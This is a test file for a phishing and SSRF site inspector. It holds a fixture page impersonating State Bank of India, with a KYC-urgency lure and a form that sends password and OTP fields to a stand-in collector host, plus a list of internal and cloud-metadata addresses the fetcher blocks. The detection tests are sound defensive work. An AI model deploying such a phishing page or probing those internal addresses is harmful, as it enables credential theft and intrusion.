"""Site inspector: SSRF guard, HTML analysis and scoring rules (no network except the blocked checks)."""
from __future__ import annotations

import asyncio

import pytest

from app.services import site_inspector as si
from app.services.safe_fetch import FetchResult, Hop, _is_public, fetch_page

PHISH_HTML = """<html><head><title>SBI Net Banking - KYC Update</title>
<script>var p='%s';eval(atob('YWxlcnQoMSk='));</script></head>
<body><h1>State Bank of India</h1>
<p>Dear customer, your account will be blocked within 24 hours. Update your KYC immediately to avoid suspension.</p>
<form action="http://collector.example-bad.xyz/p.php" method="post">
<input name="username" placeholder="Username"><input type="password" name="pass"><input name="otp" placeholder="Enter OTP">
</form><a href="#">Home</a><a href="#">Help</a><a href="#">Contact</a>
<iframe src="https://track.example-bad.xyz/x" style="display:none"></iframe></body></html>""" % ("A" * 450)

BENIGN_HTML = """<html><head><title>Example Domain</title></head><body><h1>Example Domain</h1>
<p>This domain is for use in illustrative examples in documents. You may use this domain in literature without
prior coordination or asking for permission.</p><a href="https://www.iana.org/domains/example">More information...</a></body></html>"""


def _fetched(url: str, html: str, tls_valid: bool = True) -> FetchResult:
    return FetchResult(requested_url=url, final_url=url, status=200, headers={"content-type": "text/html; charset=utf-8"},
                       body=html.encode(), content_type="text/html; charset=utf-8", hops=[Hop(url, 200)],
                       tls={"valid": tls_valid, "issuer": "Test CA", "expiresInDays": 60, "validDays": 90} if url.startswith("https") else None,
                       peer_ip="93.184.215.14", elapsed_ms=40)


class _Rep:
    def __init__(self, verdict="NO_THREAT_DETECTED", status="ok"):
        self.verdict, self.status = verdict, status

    async def check(self, facts, timeout, deep=False):
        return {"verdict": self.verdict, "status": self.status,
                "sources": [{"provider": "google_safe_browsing", "verdict": self.verdict, "status": self.status, "observedAt": 1}]}


class _Gemini:
    enabled = True

    def __init__(self, verdict="dangerous", confidence=0.95, excerpt=None):
        self.verdict, self.confidence, self.excerpt = verdict, confidence, excerpt

    async def generate_json(self, task, schema, untrusted_text, context=None, **_):
        return schema(verdict=self.verdict, confidence=self.confidence, siteType="test", purpose="test", summary="Test summary.",
                      reasons=[{"title": "r", "detail": "d", "severity": "high", "excerpt": self.excerpt}])


def _patch(monkeypatch, html: str | None, rdap: dict | None = None, error: str | None = None):
    async def fake_fetch(url):
        if error:
            return FetchResult(requested_url=url, error=error)
        return _fetched(url, html)

    async def fake_rdap(domain, timeout=6.0):
        return rdap or {"status": "ok", "ageDays": 4000, "registrar": "Test Registrar"}

    monkeypatch.setattr(si, "fetch_page", fake_fetch)
    monkeypatch.setattr(si, "rdap_lookup", fake_rdap)


# ---------------------------------------------------------------- SSRF guard

@pytest.mark.parametrize("ip,public", [
    ("127.0.0.1", False), ("10.1.2.3", False), ("192.168.0.10", False), ("172.16.5.5", False), ("169.254.169.254", False),
    ("100.64.0.1", False), ("0.0.0.0", False), ("::1", False), ("fd00::1", False), ("::ffff:127.0.0.1", False),
    ("224.0.0.1", False), ("8.8.8.8", True), ("2606:4700:4700::1111", True),
])
def test_is_public(ip, public):
    assert _is_public(ip) is public


@pytest.mark.parametrize("url,reason", [
    ("http://127.0.0.1/", "non_public"), ("http://localhost/", "non_public"), ("https://10.0.0.1/", "non_public"),
    ("http://169.254.169.254/latest/meta-data/", "non_public"), ("http://example.com:8080/", "port_8080"),
    ("http://127.0.0.1:8000/health", "port_8000"),
])
def test_fetch_blocks_internal_destinations(url, reason):
    res = asyncio.run(fetch_page(url))
    assert res.blocked and reason in (res.error or "")
    assert res.body == b""


# ---------------------------------------------------------------- HTML analysis

def test_analyze_html_extracts_phishing_traits():
    r = si.analyze_html(PHISH_HTML, "https://sbi-kyc-verify.top/login")
    assert r["title"].startswith("SBI Net Banking")
    assert r["fieldKinds"].get("password") == 1 and r["fieldKinds"].get("otp") == 1
    f = r["forms"][0]
    assert f["actionExternal"] and f["actionInsecure"] and set(f["sensitiveFields"]) == {"password", "otp"}
    assert {"eval", "atob", "long_base64"} <= set(r["obfuscation"])
    assert r["iframes"]["hidden"] == 1
    assert r["links"]["empty"] == 3
    kinds = {h["indicator"] for h in r["keywordHits"]}
    assert {"artificial_urgency", "account_verification_lure"} <= kinds
    assert "eval(" not in r["text"]  # script bodies are not visible text


def test_analyze_html_survives_garbage():
    r = si.analyze_html("<html><body><form><input type=password name=p><div></p></table><<<>>" + "x" * 10, "https://a.example/")
    assert "password" in r["fieldKinds"]
    si.analyze_html("<input type=password<<<div" + "\x00" * 5, "https://a.example/")  # must not raise


# ---------------------------------------------------------------- scoring

def test_phishing_page_is_dangerous(monkeypatch):
    _patch(monkeypatch, PHISH_HTML, rdap={"status": "ok", "ageDays": 3})
    r = asyncio.run(si.inspect_site("https://sbi-kyc-verify.top/login", reputation=_Rep()))
    assert r["verdict"] == "dangerous", (r["riskScore"], [s["title"] for s in r["signals"]])
    titles = " ".join(s["title"] for s in r["signals"])
    assert "State Bank of India" in titles and "Brand-new domain" in titles and "Sends form data to another website" in titles
    assert "Do not visit" in r["verdictText"]
    assert r["ai"]["status"] == "unavailable"
    assert any("AI analysis was unavailable" in l for l in r["limitations"])


def test_benign_page_is_likely_safe(monkeypatch):
    _patch(monkeypatch, BENIGN_HTML)
    r = asyncio.run(si.inspect_site("https://example.com/", reputation=_Rep(), gemini=_Gemini("likely_safe", 0.9)))
    assert r["verdict"] == "likely_safe" and r["safetyScore"] >= 70


def test_ai_alone_cannot_make_site_dangerous(monkeypatch):
    _patch(monkeypatch, BENIGN_HTML)
    r = asyncio.run(si.inspect_site("https://example.com/", reputation=_Rep(), gemini=_Gemini("dangerous", 1.0)))
    assert r["verdict"] != "dangerous" and r["riskScore"] < 80


def test_ungrounded_ai_excerpt_is_dropped(monkeypatch):
    _patch(monkeypatch, BENIGN_HTML)
    r = asyncio.run(si.inspect_site("https://example.com/", reputation=_Rep(), gemini=_Gemini("caution", 0.5, excerpt="send your OTP now")))
    assert r["ai"]["reasons"][0]["excerpt"] is None


def test_malicious_reputation_forces_dangerous(monkeypatch):
    _patch(monkeypatch, BENIGN_HTML)
    r = asyncio.run(si.inspect_site("https://example.com/", reputation=_Rep("VERIFIED_MALICIOUS")))
    assert r["verdict"] == "dangerous" and r["riskScore"] >= 95


def test_missing_evidence_is_never_safe(monkeypatch):
    _patch(monkeypatch, None, error="connect_failed:timed out")
    r = asyncio.run(si.inspect_site("https://example.com/", reputation=_Rep(status="unavailable", verdict="UNKNOWN")))
    assert r["verdict"] == "unknown" and r["safetyScore"] is None
    assert r["evidenceCoverage"] == {"reputation": False, "content": False, "registration": True, "ai": False}


def test_reputation_unavailable_but_clean_page_is_not_safe(monkeypatch):
    _patch(monkeypatch, BENIGN_HTML)
    r = asyncio.run(si.inspect_site("https://example.com/", reputation=_Rep(status="unavailable", verdict="UNKNOWN")))
    assert r["verdict"] in ("unknown", "caution")


def test_private_host_is_not_fetched(monkeypatch):
    called = []

    async def fake_fetch(url):
        called.append(url)
        return FetchResult(requested_url=url)

    monkeypatch.setattr(si, "fetch_page", fake_fetch)
    r = asyncio.run(si.inspect_site("http://192.168.1.1/admin"))
    assert called == [] and r["verdict"] in ("unknown", "caution", "suspicious")


def test_rbi_bank_domain_is_official():
    from app.services.url_analysis import analyze_url, is_official
    f = analyze_url("https://sbi.bank.in/web/personal-banking")
    assert f.registrable_domain == "sbi.bank.in" and is_official("sbi.bank.in")
    assert analyze_url("https://www.hdfc.bank.in/").registrable_domain == "hdfc.bank.in"


def test_body_brand_mentions_without_data_collection_are_not_flagged(monkeypatch):
    html = ("<html><head><title>City Cycle Repairs</title></head><body><p>We accept Google Pay and Paytm. "
            "Book online and pay at the shop. Find us on Google Maps; open daily from nine to seven.</p></body></html>")
    _patch(monkeypatch, html)
    r = asyncio.run(si.inspect_site("https://citycycle-repairs.example.org/", reputation=_Rep()))
    assert not any("is not its official site" in s["title"] for s in r["signals"])


def test_scam_wording_on_established_site_is_minor(monkeypatch):
    html = ("<html><head><title>Bank Safety Centre</title></head><body><p>Beware: fraudsters claim your account will be blocked "
            "and ask you to verify your account urgently. We never ask for your OTP.</p></body></html>")
    _patch(monkeypatch, html, rdap={"status": "ok", "ageDays": 5000})
    r = asyncio.run(si.inspect_site("https://some-old-bank.example.org/safety", reputation=_Rep()))
    assert all(s["severity"] in ("low", "info") for s in r["signals"] if s["category"] == "content")
    assert r["verdict"] == "likely_safe"


def test_official_domain_never_reported_as_impersonation(monkeypatch):
    class _G(_Gemini):
        async def generate_json(self, task, schema, untrusted_text, context=None, **_):
            return schema(verdict="likely_safe", confidence=0.9, siteType="bank", purpose="banking", summary="Official site.",
                          impersonatedBrand="State Bank of India", reasons=[])
    _patch(monkeypatch, "<html><head><title>State Bank of India</title></head><body><p>Welcome to State Bank of India internet banking. "
                        "SBI never asks for your password or OTP.</p></body></html>")
    r = asyncio.run(si.inspect_site("https://sbi.bank.in/", reputation=_Rep(), gemini=_G()))
    assert r["ai"]["impersonatedBrand"] is None and r["verdict"] == "likely_safe"
